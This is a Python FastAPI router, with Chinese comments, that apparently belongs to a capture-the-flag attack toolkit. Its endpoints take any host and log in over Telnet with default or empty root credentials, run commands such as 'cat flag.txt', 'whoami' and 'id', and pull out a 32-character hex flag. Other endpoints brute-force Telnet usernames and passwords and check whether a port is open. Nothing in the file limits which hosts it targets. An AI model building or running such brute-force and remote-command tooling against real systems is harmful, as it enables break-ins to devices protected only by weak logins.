"""
Telnet漏洞利用API
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List
import sys
from pathlib import Path

# 添加backend目录到路径，确保能导入telnetlib
backend_path = Path(__file__).parent
if str(backend_path) not in sys.path:
    sys.path.insert(0, str(backend_path))

from telnet_exploit import TelnetExploit

router = APIRouter(prefix="/api/telnet", tags=["telnet"])


class TelnetExploitRequest(BaseModel):
    host: str
    port: int = 23
    username: str = "root"
    password: str = ""
    commands: Optional[List[str]] = None
    timeout: int = 10


class TelnetBruteForceRequest(BaseModel):
    host: str
    port: int = 23
    usernames: Optional[List[str]] = None
    passwords: Optional[List[str]] = None
    timeout: int = 10


@router.post("/exploit")
async def exploit_telnet(request: TelnetExploitRequest):
    """
    利用Telnet弱密码漏洞
    """
    try:
        exploit = TelnetExploit(request.host, request.port, request.timeout)
        
        commands = request.commands
        if not commands:
            commands = ["cat flag.txt", "whoami", "id", "uname -a"]
        
        result = exploit.exploit(
            username=request.username,
            password=request.password,
            commands=commands
        )
        
        if result['success']:
            # 尝试提取flag
            output = result['output']
            flag = None
            for line in output.split('\n'):
                line = line.strip()
                # 检测32位十六进制字符串（常见的flag格式）
                if len(line) == 32 and all(c in '0123456789abcdef' for c in line):
                    flag = line
                    break
            
            return {
                "success": True,
                "output": output,
                "flag": flag,
                "commands": commands,
                "credentials": {
                    "username": request.username,
                    "password": request.password or "(空)"
                }
            }
        else:
            return {
                "success": False,
                "error": result.get('error', 'Unknown error')
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


@router.post("/brute-force")
async def brute_force_telnet(request: TelnetBruteForceRequest):
    """
    暴力破解Telnet
    """
    try:
        exploit = TelnetExploit(request.host, request.port, request.timeout)
        
        result = exploit.brute_force(
            usernames=request.usernames,
            passwords=request.passwords
        )
        
        if result and result.get('success'):
            return {
                "success": True,
                "credentials": {
                    "username": result['username'],
                    "password": result['password'] or "(空)"
                },
                "message": f"成功破解! 用户名: {result['username']}, 密码: {result['password'] or '(空)'}"
            }
        else:
            return {
                "success": False,
                "message": "暴力破解失败，未找到有效凭据"
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


@router.get("/test/{host}")
async def test_telnet_connection(host: str, port: int = 23):
    """
    测试Telnet连接
    """
    try:
        import socket
        
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        
        try:
            sock.connect((host, port))
            sock.close()
            return {
                "success": True,
                "message": f"端口 {port} 开放",
                "host": host,
                "port": port
            }
        except socket.timeout:
            return {
                "success": False,
                "message": "连接超时",
                "host": host,
                "port": port
            }
        except ConnectionRefusedError:
            return {
                "success": False,
                "message": "连接被拒绝",
                "host": host,
                "port": port
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


def register_telnet_routes(app):
    """注册Telnet API路由"""
    app.include_router(router)
    print("✅ [STARTUP] Telnet漏洞利用API注册成功")
